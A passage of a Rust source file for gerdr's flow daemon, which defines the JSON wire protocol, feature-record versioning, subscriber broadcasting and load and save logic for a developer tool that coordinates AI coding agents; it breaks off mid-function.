//! The flow daemon (`gerdr --flow`): the one writer of feature records.
//!
//! One runs per user, on `flow.sock` in gerdr's runtime folder. It holds
//! every feature of the projects asked for, whole (history and review rounds
//! too), each at a `Version`. A desktop asks for a project's features
//! (`Load`), says which projects it shows (`Subscribe`), and has the flow
//! change a record by a command (`Command`): no desktop writes one. Every
//! change goes to every desktop showing that project (`Changed`).
//!
//! The wire is JSON, a message a line. Every connection starts with
//! `Hello`: a desktop of another `PROTOCOL`, or of another build (`build`),
//! tells the daemon to `Quit` and starts its own. A daemon outlives the
//! desktop that started it, and an old build would drop the fields it
//! doesn't know from every record it saves. It ends once idle (`IDLE`).
//! See ADRs 0013 and 0015.

mod access;
pub(crate) mod acted;
pub(crate) mod ask;
pub(crate) mod agent_pane;
pub mod button;
pub mod client;
pub mod engine;
mod gerdr_state;
mod gerdr_watch;
pub(crate) mod github;
mod lines;
mod live;
pub(crate) mod outcome;
mod pr;
pub mod sandbox_ask;
mod shipping;
pub mod spaces;
mod stages;
pub mod view;
pub(crate) mod watching;

use std::{
    collections::{BTreeMap, BTreeSet},
    io::{BufRead, BufReader, Write},
    path::{Path, PathBuf},
    sync::{Arc, Mutex, PoisonError},
    time::{Duration, Instant},
};

use serde::{Deserialize, Serialize};

use crate::feature::{Feature, Stage, store};
use crate::features::stages::fix::{FixStart, Go};
use crate::machines::work::WorkEvent;
use crate::sys::ipc::{Listener, Stream};
use engine::{Alone, Audience};

/// What a desktop and the daemon must both speak; a daemon of another is
/// told to quit.
pub const PROTOCOL: u32 = 25;

/// The command line option that runs the daemon.
pub const COMMAND: &str = "--flow";

/// A record's version: the daemon's start, and a count of its changes since.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Version {
    pub boot: u64,
    pub n: u64,
}

/// A record as the daemon holds it.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Held {
    pub feature: Feature,
    pub version: Version,
}

/// What a desktop asks.
#[derive(Debug, Serialize, Deserialize)]
// Tagged outside, not inside: serde reads an inside tag's content as it
// buffers it, and fails on a map keyed by numbers (`Feature::fix_asked`).
#[serde(rename_all = "snake_case")]
pub enum Request {
    Hello {
        protocol: u32,
        /// What a pane the daemon makes needs of this desktop's display
        /// (`Herdr::pane_env`): the last one told is used.
        #[serde(default)]
        display: Option<Display>,
        /// What kind of client this connection is: none said, a desktop.
        #[serde(default)]
        kind: ClientKind,
    },
    /// Read project `project`'s features from disk again, and answer them.
    Load {
        project: String,
    },
    /// This connection hears the changes of `projects` from now on.
    Subscribe {
        projects: Vec<String>,
    },
    /// This connection shows `projects` now, in place of what it said
    /// before (its shown projects): their GitHub state is read every
    /// `github::state::EVERY` (ADR 0033), and sent to it at once. Not
    /// answered.
    Showing {
        projects: Vec<String>,
    },
    /// Read project `project`'s GitHub state now (a GitHub round), with
    /// `pulls` its open pull requests too (read only while a client asks,
    /// `github::state::PULLS_FOR`): what comes of it goes to every client
    /// showing it, even unchanged. Not answered.
    RefreshGithub {
        project: String,
        #[serde(default)]
        pulls: bool,
    },
    /// Have the flow do `act` to feature `slug` of `project`.
    Command {
        project: String,
        slug: String,
        act: Act,
    },
    /// Feature `slug`'s diff, read now, for a browser's Code review: its
    /// files and the gate Approve asks; of repository `repo`'s `file`, its
    /// hunks with the comments and findings on them
    /// (`code_review_flow::diff_of`). Answered `Diff`.
    DiffOf {
        project: String,
        slug: String,
        #[serde(default)]
        repo: Option<String>,
        #[serde(default)]
        file: Option<String>,
    },
    /// What agent pane `pane` of `project`'s session says for a web
    /// client's chat, beside its screen and transcript (`live::chat_of`):
    /// the ask it waits on, its side questions, a reply held for its
    /// compact, the tools its hooks say run. Answered `Chat`.
    Chat {
        project: String,
        pane: String,
    },
    /// What this desktop knows of the panes of the project it shows, sent
    /// on its subscription: the daemon runs that project's flow with them,
    /// and this desktop does what the flow asks of it there. Not answered.
    Facts {
        facts: Box<engine::PaneFacts>,
    },
    /// Connect machine `name` again, its link starting over. Not answered
    /// but with `Subscribed`.
    RetryMachine {
        name: String,
    },
    /// Asked by the flow daemon of another machine: how the panes of
    /// `project`'s features written here stand, unless that is still what
    /// it was at `known` (a `Reply::View`'s `stamp`).
    View {
        project: String,
        known: u64,
    },
    /// Asked by the flow daemon of another machine of feature `slug` of
    /// `project`, written here or taken from here (`lease::LeaseAsk`).
    Lease {
        project: String,
        slug: String,
        ask: crate::feature::lease::LeaseAsk,
    },
    /// Start or stop project `project`'s run commands, or say how they
    /// stand. Answered `Done` or `Refused`.
    RunCommands {
        project: String,
        ask: crate::projects::run_commands::Ask,
    },
    /// How project `project`'s run commands stand.
    RunStanding {
        project: String,
    },
    /// How command `only` of project `project` stands, with the end of its
    /// console's output.
    RunConsole {
        project: String,
        only: String,
    },
    /// Project `project`'s settings (`projects::settings`), moved out of
    /// its project file first if they weren't yet. Answered `Settings`.
    Settings {
        project: String,
    },
    /// Make project `project`'s settings `settings`, unless those held
    /// aren't of stamp `base` any more (none: whatever they are). Answered
    /// `SettingsSaved`, else `Settings` with those held. Every client
    /// showing the project is sent `Settings` (ADR 0021).
    SetSettings {
        project: String,
        settings: Box<crate::projects::settings::ProjectSettings>,
        #[serde(default)]
        base: Option<String>,
    },
    /// Project `project`'s home setup is asked `ask` (ADR 0022). Answered
    /// `Done` or `Refused`; where it stands comes as `Reply::HomeSetup`.
    HomeSetup {
        project: String,
        ask: crate::projects::home_setup::Ask,
    },
    /// Start an agent drafting the files of project `project`'s home, set
    /// up, for the user to commit: answered at once, with its pane. `agent`
    /// is the command of one installed. Taken once the setup is done.
    HomeDraft {
        project: String,
        agent: String,
    },
    /// Save a project's file, which the daemon alone writes (ADR 0024).
    /// Answered `Kept`; every client is sent `Project` once it is saved.
    SaveProject {
        save: crate::projects::keeper::Save,
    },
    /// Remove project `project`'s files, last seen as of digest `seen`:
    /// forgotten. Answered as `SaveProject` is.
    ForgetProject {
        project: String,
        seen: Option<u64>,
    },
    /// gerdr's live hooks in the agents' files, for a client with no window
    /// to add them. Answered `Done` with how they stand, or `Refused`.
    LiveHooks {
        ask: crate::agents::integrations::live_hooks::Ask,
    },
    /// The review comments of the repositories panel or of a worktree's
    /// diff, kept by the daemon (ADR 0026). Answered `Done` with the
    /// review asked for, else `Error`.
    Review {
        ask: crate::git::repos::review::Ask,
    },
    /// Do `work` in git for this client (ADR 0026). Not answered: what it
    /// comes to is sent as `Reply::Git`, on this connection, as it comes.
    /// A connection asking this asks nothing else after its hello.
    Git {
        work: Box<crate::git::work::Work>,
    },
    Quit,
}

/// What kind of client a connection is (ADR 0018). A desktop has herdr and
/// a window: it does what the flow asks of it. A web client has neither:
/// what its commands ask of herdr or a desktop is done by the daemon or the
/// desktop running the project's flow, and it is never asked anything.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ClientKind {
    #[default]
    Desktop,
    Web,
}

/// A desktop's display, as a pane the daemon makes takes it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Display {
    pub wayland: String,
    pub x: Option<String>,
    pub dark: bool,
}

/// What a desktop asks the flow to do to a feature (ADR 0014): each is the
/// engine's method of that name, run by the daemon (`Engine::act`).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Act {
    /// Start `stage`'s agent: a new one (`fresh`), or the last one's chat.
    Start {
        stage: Stage,
        fresh: bool,
    },
    /// Go back to `stage`'s last agent's chat, in a new tab.
    Resume {
        stage: Stage,
    },
    /// Send the prompt `stage`'s agent waits for.
    Send {
        stage: Stage,
    },
    Continue {
        stage: Stage,
    },
    /// Answers whether it was approved.
    Approve {
        stage: Stage,
    },
    SendBack {
        stage: Stage,
        comments: String,
    },
    /// `picked`: the user just picked it for the round starting next,
    /// which isn't asked once more.
    FreshFixes {
        fresh: bool,
        #[serde(default)]
        picked: bool,
    },
    FreshMilestones {
        fresh: bool,
    },
    /// Answers whether it started.
    StartUnplannedFixRound {
        asked: Stage,
        what: String,
        input: PathBuf,
        plan: String,
    },
    /// Answers whether they went.
    MakeUnplannedFixes,
    FixRoundGivesBack {
        back: crate::feature::fix_round::GiveBack,
    },
    FixRoundAsked {
        asked: Vec<crate::feature::fix_round::Asked>,
    },
    /// Answers the input file written, if any.
    FixInput {
        what: String,
        text: String,
        again: Option<FixStart>,
    },
    /// Answers whether it was sent.
    SendToBuild {
        asked: Stage,
        what: String,
        text: String,
        again: Option<FixStart>,
    },
    FindingsGo {
        unplanned: bool,
    },
    OfferFixes {
        text: String,
    },
    /// After a decision on a finding, `done` saying which, its toast with
    /// `undo`.
    AfterDecision {
        done: String,
        #[serde(default)]
        undo: Option<Box<button::Button>>,
    },
    VerifyFixesGo {
        unplanned: bool,
    },
    PlanVerifyFixes,
    MakeVerifyFixes,
    /// Answers whether they went.
    MakeFixes,
    FixPlanSendBack {
        comments: String,
    },
    /// Answers whether they went. `fresh`: see `Engine::fixes_go`.
    FixesGo {
        go: Go,
        #[serde(default)]
        fresh: Option<bool>,
    },
    DropFixPlan,
    AskFixPlan,
    /// Answers the file the comments were kept in, if any.
    KeepComments,
    WriteFinalPlan,
    /// Ask an agent to write the feature's Ship summary again.
    WriteSummary,
    ChangeDecisions,
    SkipPlanReview,
    AskReviewer,
    CloseParkedReviewer,
    /// Answers whether setup started.
    StartSetup {
        only: Option<Vec<String>>,
    },
    SetUpAgain,
    RunVerify,
    Recheck,
    BackToVerify,
    LoadCriteria,
    StopChecks {
        index: Option<usize>,
    },
    RerunFailedChecks,
    RerunCheck {
        index: usize,
    },
    StartRetro {
        sent: Option<PathBuf>,
    },
    CloseRetroAgent,
    /// Start agent CLI `command` as the feature's own agent, for `task`
    /// if any (`Engine::start_own_agent`): answers whether it started one.
    OwnAgent {
        command: String,
        task: Option<Box<crate::features::stages::agents::OwnTask>>,
    },
    /// Run `stage`'s next agent at the next place (`Engine::next_place`):
    /// answers the place it now runs at, if it was taken.
    NextPlace {
        stage: Stage,
    },
    /// Stop `stage`'s agent on the machine it runs on.
    StopOnMachine {
        stage: Stage,
    },
    /// Move the feature, written on another machine, here (`forced`: all the
    /// same): answers a `lease::TakeAnswer`.
    Take {
        forced: bool,
    },
    /// Stop moving it here.
    StopTake,
    /// Hand it back to the machine it was taken over from.
    HandBack,
    /// Do `what` to the sandbox of the feature, written on another machine.
    SandboxAfar {
        what: crate::features::stages::gerdr_sandbox::StopFor,
    },
    ReadAndTick {
        stage: Stage,
    },
    Tick {
        patch: Option<String>,
        by: String,
    },
    RefreshGraphs {
        only_missing: bool,
    },
    /// Reopen done `stage`, the next stage's agent stopped.
    Reopen {
        stage: Stage,
    },
    /// Start current `stage` over: answers whether it was.
    StartOver {
        stage: Stage,
    },
    /// Run `stage` with agent `name` from its next start on; none: the one
    /// it gets anyway.
    PickAgent {
        stage: Stage,
        name: Option<String>,
    },
    /// Start `stage`'s `agent` on `value` of `kind`; none: its own default.
    StagePick {
        stage: Stage,
        agent: String,
        kind: crate::features::stages::agents::PickKind,
        value: Option<String>,
    },
    /// Tick files viewed, or untick them, in Code review: `one`, a single
    /// file toggled; else as a folder's checkbox sets them all. Answers how
    /// many were left out for changes not committed; none when refused.
    Viewed {
        files: Vec<crate::feature::viewed::ManyFile>,
        one: bool,
    },
    /// Code review's comments went to a fix round: its fixes show as made.
    CommentFixRound,
    /// Delete screenshot `name` of criterion `id`: answers whether it was
    /// on it.
    DeleteShot {
        id: String,
        name: String,
    },
    /// Keep comments `sent` with `stage`'s draft just sent back.
    SentBackComments {
        stage: Stage,
        sent: Vec<crate::feature::fix_round::Asked>,
    },
    /// Do `op` to the agent in herdr pane `pane` of the project's session,
    /// as its chat would: by the desktop running the project's flow, else
    /// by the daemon (`live`). Sent with no slug.
    Chat {
        pane: String,
        op: ChatOp,
    },
    /// Make a new feature of the project titled `title` with `work`, its
    /// Starting page shown (`focus`) or behind; `was`: the start of an
    /// issue begun before its dialog. Answers its slug, or none. Sent with
    /// no slug.
    MakeFeature {
        title: String,
        then: crate::features::starting::Then,
        focus: bool,
        work: Box<crate::features::starting::Work>,
        was: Option<String>,
    },
    /// Start a feature from `issue`: its Starting page opens at once, and
    /// the issue is read and taken; `from`, where its team's settings are.
    /// Sent with no slug.
    StartFromIssue {
        from: Option<std::path::PathBuf>,
        issue: Box<crate::inbox::issues::Issue>,
        /// A web client's: made at once once read, with no dialog.
        #[serde(default)]
        web: Option<Box<crate::features::starting::WebIssue>>,
    },
    /// Retry, stop or discard the start of the feature, asked already.
    Starting {
        act: crate::features::starting::Act,
    },
    /// Make the feature's approved retro a new feature.
    RetroFeature,
    /// Let the feature's agents read `repo`'s main checkout.
    AddContext {
        repo: crate::feature::ContextRepo,
    },
    /// Stop offering context repository `key`: answers it, for Undo.
    DropContext {
        key: String,
    },
    /// Undo `DropContext`: answers whether it came back.
    RestoreContext {
        repo: crate::feature::ContextRepo,
    },
    /// The feature was made from feature `from`'s approved retro.
    RetroCreated {
        from: String,
        title: String,
    },
    /// The feature's retro proposals `filed` were filed.
    RetroFiled {
        filing: crate::feature::filing::Filing,
        filed: Vec<crate::inbox::tracker::Filed>,
    },
    /// Start the feature's sandbox with the commands its record says, stop
    /// it (`Stop`), or open a shell in it (`Shell`), run by the daemon.
    SandboxRun {
        run: crate::features::stages::gerdr_sandbox::SandboxAct,
        /// Asked by a stage agent through `sandbox-run` (`sandbox_ask`), not
        /// by a desktop: what the flow says goes to the project's desktop,
        /// and the answer is `agent_sandbox`'s.
        #[serde(default, skip_serializing_if = "std::ops::Not::not")]
        by_agent: bool,
    },
    /// A desktop closed the tab of `pane`, and herdr said so: a run held
    /// for its prompt there forgets it at once. Sent with no slug.
    TabClosed {
        pane: String,
    },
    /// Make repository `repo` (a `Repo::key`) one the feature changes.
    Touch {
        repo: String,
    },
    /// Bring `adds` into the feature's folders: worktrees made, then kept.
    LinkRepos {
        adds: Vec<crate::feature::layout::AddSpec>,
    },
    /// Move the review's worktrees to the heads GitHub has now.
    UpdatePrHead,
    /// Read the pull requests under review now: a GitHub round of the
    /// project. Sent with no slug.
    ReadPrReviews,
    /// Review pull requests `picks` as one new feature, of the repositories
    /// of `root` and linked projects `links`, titled `title` (empty: after
    /// the first), its AI review started by `reviewer`. Sent with no slug.
    StartReview {
        root: Box<crate::feature::layout::Root>,
        links: Vec<crate::feature::layout::LinkSpec>,
        picks: Vec<crate::features::pr::review::Pick>,
        title: String,
        reviewer: Option<String>,
    },
    /// Change the review's pull requests to `picks`, as the review dialog
    /// has them; a `title` given titles it so.
    AddPulls {
        root: Box<crate::feature::layout::Root>,
        links: Vec<crate::feature::layout::LinkSpec>,
        picks: Vec<crate::features::pr::review::Pick>,
        title: String,
    },
    /// Finish the review, its pull request ended: done, what it ends
    /// said (`PrChange::Finish`, then `ShipRun::Finished`).
    FinishReview,
    /// Ship's git work, run by the daemon.
    ShipRun {
        run: Box<crate::features::shipping::run::ShipRun>,
    },
    /// A change Ship makes to the feature's record.
    Ship {
        change: Box<crate::features::shipping::change::ShipChange>,
    },
    /// A change the sandbox makes to the feature's record.
    Sandbox {
        change: Box<crate::features::stages::sandbox_change::SandboxChange>,
    },
    /// A small change a desktop makes to the feature's record.
    Record {
        change: crate::features::record_change::RecordChange,
    },
    /// A change research makes to the feature's record.
    Research {
        change: crate::features::stages::research_change::ResearchChange,
    },
    /// Change the line comments on `file` (see `DocCommentChange`): the
    /// daemon writes them. Answers why not, if not.
    DocComment {
        file: crate::features::stages::doc_review::DocFile,
        change: crate::features::stages::doc_review::DocCommentChange,
    },
    /// Change Code review's comments (see `DocCommentChange`; there a
    /// comment is added only as `Insert`, quoting the diff's lines): the
    /// daemon writes them (ADR 0020). Answers why not, if not.
    CodeComment {
        change: crate::features::stages::doc_review::DocCommentChange,
    },
    /// Send Code review's comments to the Build agent: to plan their fixes,
    /// or, `unplanned`, to make them from a plan gerdr writes of them. Once
    /// sent they are deleted. Answers why not, if not.
    CodeReviewFixes {
        unplanned: bool,
    },
    /// Stop research `id`'s agent: its tab closes, and the watch takes it
    /// as stopped. Answers why not, if not.
    StopResearch {
        id: u32,
    },
    /// A change reviewing or watching its pull requests makes to the
    /// feature's record.
    Pr {
        change: Box<crate::features::pr::change::PrChange>,
    },
    /// A change the user makes to the feature's manual test.
    Manual {
        change: crate::features::stages::manual_test::ManualChange,
    },
    /// Mark the feature's manual test passed, once every criterion is.
    ManualPassed,
    /// Send its manual test's failures and issues to Build: planned
    /// first, or made at once (`unplanned`).
    ManualFixesGo {
        unplanned: bool,
    },
    /// A change the user makes to the feature's plan review suggestions.
    PlanReview {
        change: crate::features::stages::plan_review::PlanChange,
    },
    /// A change the user makes to the feature's AI review.
    Review {
        change: crate::features::stages::review::ReviewChange,
    },
    /// Read the feature's code and files again (`probe_feature`); `fetch`
    /// asks origin now, not when next due, and `prs` has a GitHub round of
    /// its project read its pull requests (ADR 0033).
    Probe {
        prs: bool,
        fetch: bool,
    },
}

/// What a client's chat does to its agent (`Act::Chat`).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ChatOp {
    /// Through the agent driver: a line typed (a side question is
    /// followed for its answer), a mode, model or effort switched, a
    /// compact, a menu answered.
    Drive(crate::chat::drive::Act),
    /// Answer its ask `ask`; with `answers`, its questions.
    Answer {
        ask: String,
        reply: crate::chat::live::AskReply,
        #[serde(default)]
        answers: Option<crate::chat::live::Answers>,
    },
    /// Have it compact its context, then send `text` once it did
    /// (`chat::compact_send`): held meanwhile.
    CompactSend { text: String },
    /// Take back the reply held for its compact: answers its words.
    TakeBack,
}

/// How a piece of news is shown.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Level {
    Success,
    Notice,
    Warning,
    Error,
}

/// What the daemon answers, or sends unasked (`Changed`).
#[derive(Debug, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Reply {
    Hello {
        protocol: u32,
        boot: u64,
        /// The daemon's `build`: none from one older than this field.
        #[serde(default)]
        build: String,
        /// The gerdr version it is, as its user knows it.
        #[serde(default)]
        version: String,
    },
    Loaded {
        features: Vec<Held>,
        /// The project's feature files that weren't loaded, by place, as
        /// `problems::report_at` keeps them: the desktop shows them.
        #[serde(default)]
        problems: Vec<(String, String)>,
        /// How many records had their history moved to files of their own
        /// (`store::take_moved`): the desktop tells the user.
        #[serde(default)]
        moved: usize,
    },
    Subscribed,
    /// A feature's diff, as a browser shows it (`Request::DiffOf`).
    Diff {
        diff: Box<crate::features::stages::code_review_flow::DiffPage>,
    },
    Accepted {
        version: Version,
    },
    /// The put was on an older version: this is the record now.
    Stale {
        now: Box<Held>,
    },
    Changed {
        held: Box<Held>,
    },
    /// The command was done: `value` is what its act answers, `said` what
    /// the flow asks of the desktop that sent it.
    Done {
        #[serde(default)]
        value: serde_json::Value,
        #[serde(default)]
        said: Vec<engine::Effect>,
        /// The records the command changed, as saved: told before the
        /// subscription tells them, for what the desktop does next.
        #[serde(default)]
        changed: Vec<Held>,
    },
    /// The command wasn't done, for this reason.
    Refused {
        why: String,
        level: Level,
    },
    /// What the flow did on its own, for the desktops showing `project`.
    News {
        project: String,
        slug: String,
        text: String,
        level: Level,
    },
    Error {
        why: String,
    },
    /// What git work asked on this connection came to (`Request::Git`).
    Git {
        event: Box<crate::git::repos::RepoEvent>,
    },
    /// What an agent pane says for a web client's chat (`Request::Chat`).
    Chat {
        chat: serde_json::Value,
    },
    /// What the flow asks of the desktop running a project's flow (one that
    /// shows it: see `Request::Facts`).
    Said {
        effect: Box<engine::Effect>,
        /// When the flow said it to the web clients, in ms since the epoch,
        /// later each time: a web client knows by it what it heard (0: to a
        /// desktop).
        #[serde(default)]
        at: u64,
    },
    /// What the flow has under way, to every desktop, as it changes.
    Mirror {
        mirror: Box<crate::features::Mirror>,
    },
    /// Feature `slug` of `project` is no longer written here: it moved to
    /// another machine, or its record went aside.
    Gone {
        project: String,
        slug: String,
    },
    /// How the panes of the project asked for stand, and its features
    /// changed since: as `stamp` says. `None`: still as known.
    View {
        stamp: u64,
        live: Option<Box<crate::feature::view::Live>>,
    },
    /// What was asked (`Request::Lease`) was done, or why not.
    Leased {
        refused: Option<String>,
    },
    /// Project `project`'s settings as the daemon holds them: asked, sent
    /// to every client showing it as they change, or answering a change
    /// refused as made on others (`Request::SetSettings`).
    Settings {
        project: String,
        settings: Box<crate::projects::settings::ProjectSettings>,
        stamp: String,
    },
    /// Project `project`'s settings file stopped reading, as `why` says:
    /// sent to every client showing it, once a break.
    SettingsUnread {
        project: String,
        why: String,
    },
    /// The settings asked were saved, of stamp `stamp`.
    SettingsSaved {
        stamp: String,
    },
    /// Where project `project`'s home setup stands: sent to every client as
    /// it changes, as the project may not be in their list yet.
    HomeSetup {
        project: String,
        standing: Box<crate::projects::home_setup::Standing>,
    },
    /// What became of a project's file (`Request::SaveProject`).
    Kept {
        kept: crate::projects::keeper::Kept,
    },
    /// Project `project`'s file was saved or removed: sent to every client,
    /// which reads it. Not what it holds, which may be older than what the
    /// client saved since.
    Project {
        project: String,
    },
    /// What a probe of a feature read, to the desktops showing its project.
    Probed {
        project: String,
        slug: String,
        probe: Box<crate::feature::ship::Probe>,
    },
    /// Project `project`'s GitHub state, whole (ADR 0033): sent to every
    /// client showing it when a round changed it, and to a client as it
    /// starts watching it.
    Github {
        project: String,
        version: Version,
        state: Box<crate::github::state::GithubState>,
    },
}

/// This process's binary, told apart from another build of it: its size
/// and when it was written. The binary as it was started, even once
/// replaced on disk.
pub fn build() -> String {
    crate::sys::process::own_binary().map_or_else(
        |err| {
            tracing::warn!("flow: own binary: {err}");
            String::new()
        },
        |meta| {
            let written = (meta.modified().ok())
                .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
                .map_or(0, |d| d.as_nanos());
            format!("{}-{written}", meta.len())
        },
    )
}

/// The daemon's socket.
pub fn socket() -> Option<PathBuf> {
    Some(crate::phone::control::dir()?.join("flow.sock"))
}

/// Where the daemon keeps the display a desktop last told it: a daemon
/// started with none open makes its panes on it.
fn display_path() -> Option<PathBuf> {
    Some(crate::phone::control::dir()?.join("flow-display.json"))
}

/// Where a daemon the desktop starts logs.
pub fn log_path() -> Option<PathBuf> {
    Some(crate::phone::control::dir()?.join("flow.log"))
}

/// Where project `project`'s feature files' problems are kept from:
/// `problems::report_at`'s place prefix.
pub fn files_under(root: Option<&Path>, project: &str) -> String {
    let dir = store::project_dir(root, project);
    format!("{}{}", dir.display(), std::path::MAIN_SEPARATOR)
}

/// The last time anything under `dir` changed, `depth` folders down: in
/// seconds and nanoseconds, nothing when there is nothing.
fn files_changed(dir: &Path, depth: u32) -> Option<(u64, u32)> {
    let mut last = None;
    for entry in std::fs::read_dir(dir).ok()?.filter_map(Result::ok) {
        let Ok(meta) = entry.metadata() else {
            continue;
        };
        let at = (meta.modified().ok())
            .and_then(|at| at.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| (d.as_secs(), d.subsec_nanos()));
        last = last.max(at);
        if meta.is_dir() && depth > 0 {
            last = last.max(files_changed(&entry.path(), depth - 1));
        }
    }
    last
}

/// A connection hearing changes.
struct Subscriber {
    id: u64,
    out: Stream,
    projects: BTreeSet<String>,
    /// What it last told of the panes of the project it shows.
    facts: Option<engine::PaneFacts>,
    /// The projects it shows (`Request::Showing`): their GitHub state is
    /// read and sent to it (ADR 0033).
    shown: BTreeSet<String>,
    /// It was sent `State::mirror` as it is now.
    mirrored: bool,
    /// A web client is never asked to do what the flow says (`Said`), only
    /// told what it says with no desktop there (`State::tell_web`).
    kind: ClientKind,
}

/// What the daemon holds.
pub struct State {
    /// Where the features are (`None`: the data folder).
    root: Option<PathBuf>,
    boot: u64,
    n: u64,
    /// By project, then slug: each record, its version and its JSON.
    held: BTreeMap<String, BTreeMap<String, (Held, Vec<u8>)>>,
    subscribers: Vec<Subscriber>,
    /// What the flow has under way, as the desktops were last sent it.
    mirror: crate::features::Mirror,
    /// By project: what the flow asked a desktop to do while none showed
    /// it, for the first one that does.
    waiting: BTreeMap<String, Vec<engine::Effect>>,
    /// By project: the lock saying a gerdr writes its features here, for
    /// another machine taking one over (`lease::open_script`).
    locks: BTreeMap<String, crate::projects::lock::ProjectLock>,
    /// The home setups (ADR 0022).
    homes: crate::projects::home_setup::daemon::Homes,
    /// The projects' run commands (ADR 0025).
    runs: crate::projects::run_commands::Runs,
    /// What the flow said to the web clients, each with when: the last
    /// `SAID_KEPT`, for one that links again.
    // shortcut: in memory, gone when the daemon stops; keep on disk if that bites.
    said: std::collections::VecDeque<(u64, engine::Effect)>,
}

/// How many messages to the web clients the daemon keeps.
const SAID_KEPT: usize = 20;

impl State {
    pub fn new(root: Option<PathBuf>, boot: u64) -> Self {
        Self {
            root,
            boot,
            n: 0,
            held: BTreeMap::new(),
            subscribers: Vec::new(),
            mirror: Default::default(),
            waiting: BTreeMap::new(),
            locks: BTreeMap::new(),
            homes: Default::default(),
            runs: Default::default(),
            said: Default::default(),
        }
    }

    /// Feature `slug` of `project`, as held.
    pub fn feature(&self, project: &str, slug: &str) -> Option<&Feature> {
        Some(&self.held.get(project)?.get(slug)?.0.feature)
    }

    /// The version feature `slug` of `project` is held at.
    pub fn feature_version(&self, project: &str, slug: &str) -> Option<Version> {
        Some(self.held.get(project)?.get(slug)?.0.version)
    }

    fn next(&mut self) -> Version {
        self.n += 1;
        Version {
            boot: self.boot,
            n: self.n,
        }
    }

    /// Read project `project` from disk again: a record the same as held
    /// keeps its version, a changed one gets a new one and is sent on.
    pub fn load(&mut self, project: &str) -> Result<Vec<Held>, String> {
        // What was handed over and never taken goes back first.
        if self.root.is_none() && !self.held.contains_key(project) {
            crate::machines::lease::restore_left_records(project);
        }
        if self.root.is_none() && !self.locks.contains_key(project) {
            let dir = crate::feature::lease::lock_dir(&crate::projects::data_dir());
            match crate::projects::lock::ProjectLock::take(&dir, project) {
                Ok(lock) => drop(self.locks.insert(project.to_owned(), lock)),
                Err(err) => tracing::warn!("flow: saying {project} is written here: {err}"),
            }
        }
        let features = store::load_all(self.root.as_deref(), project)?;
        let mut old = self.held.remove(project).unwrap_or_default();
        let mut now = BTreeMap::new();
        let mut out = Vec::new();
        for feature in features {
            let bytes = serde_json::to_vec(&feature).map_err(|e| e.to_string())?;
            let held = match old.remove(&feature.slug) {
                Some((held, was)) if was == bytes => held,
                _ => {
                    let held = Held {
                        version: self.next(),
                        feature,
                    };
                    self.send(&held);
                    held
                }
            };
            now.insert(held.feature.slug.clone(), (held.clone(), bytes));
            out.push(held);
        }
        self.held.insert(project.to_owned(), now);
        Ok(out)
    }

    /// Save `feature` if it was changed from the version held.
    pub fn put(&mut self, mut feature: Feature, base: Option<Version>) -> Reply {
        // As the record is saved, so a load finds it the same.
        feature.version = crate::feature::VERSION;
        let project = feature.project.clone();
        if !self.held.contains_key(&project)
            && let Err(why) = self.load(&project)
        {
            return Reply::Error { why };
        }
        let held = self.held.get(&project).and_then(|p| p.get(&feature.slug));
        if let Some((now, _)) = held
            && Some(now.version) != base
        {
            return Reply::Stale {
                now: Box::new(now.clone()),
            };
        }
        if let Err(err) = store::save(self.root.as_deref(), &feature) {
            return Reply::Error {
                why: err.to_string(),
            };
        }
        let bytes = match serde_json::to_vec(&feature) {
            Ok(bytes) => bytes,
            Err(err) => {
                return Reply::Error {
                    why: err.to_string(),
                };
            }
        };
        let held = Held {
            version: self.next(),
            feature,
        };
        self.send(&held);
        let version = held.version;
        (self.held.entry(project).or_default()).insert(held.feature.slug.clone(), (held, bytes));
        Reply::Accepted { version }
    }

    /// Feature `slug` of `project` is no longer written here: its record
    /// went from its folder. Held no more, and gone from the desktops.
    pub fn forget(&mut self, project: &str, slug: &str) {
        if (self.held.get_mut(project))
            .and_then(|p| p.remove(slug))
            .is_none()
        {
            return;
        }
        self.n += 1;
        let gone = || Reply::Gone {
            project: project.to_owned(),
            slug: slug.to_owned(),
        };
        self.tell(project, gone);
    }

    /// Send `held` to everyone showing its project; one that can't take it
    /// is let go.
    fn send(&mut self, held: &Held) {
        let changed = || Reply::Changed {
            held: Box::new(held.clone()),
        };
        self.tell(&held.feature.project, changed);
    }

    /// Send `reply` to everyone showing `project`; one that can't take it
    /// is let go.
    fn tell(&mut self, project: &str, reply: impl FnOnce() -> Reply) {
        self.tell_those(|s| s.projects.contains(project), reply);
    }

    /// Send `reply` to every subscriber `to` says; one that can't take it
    /// is let go.
    fn tell_those(&mut self, to: impl Fn(&Subscriber) -> bool, reply: impl FnOnce() -> Reply) {
        if !self.subscribers.iter().any(&to) {
            return;
        }
        let line = match serde_json::to_string(&reply()) {
            Ok(line) => line,
            Err(err) => return tracing::warn!("flow: {err}"),
        };
        self.subscribers.retain_mut(|s| {
            !to(s)
                || writeln!(s.out, "{line}")
                    .inspect_err(|err| tracing::info!("flow: subscriber {} gone: {err}", s.id))
                    .is_ok()
        });
    }

    /// Project `project`'s feature files the last read couldn't load.
    fn problems(&self, project: &str) -> Vec<(String, String)> {
        crate::problems::at_under(
            store::FILE_PROBLEMS,
            &files_under(self.root.as_deref(), project),
        )
    }

    /// The desktop running project `project`'s flow: the first one showing
    /// it, and what it knows of its panes.
    fn runner(&self, project: &str) -> Option<(u64, &engine::PaneFacts)> {
        (self.subscribers.iter()).find_map(|s| {
            let facts = s.facts.as_ref().filter(|_| s.kind == ClientKind::Desktop)?;
            (facts.shown.as_deref() == Some(project)).then_some((s.id, facts))
        })
    }

    /// A desktop, the first there: any tells the user of any feature.
    fn any_desktop(&self) -> Option<u64> {
        (self.subscribers.iter())
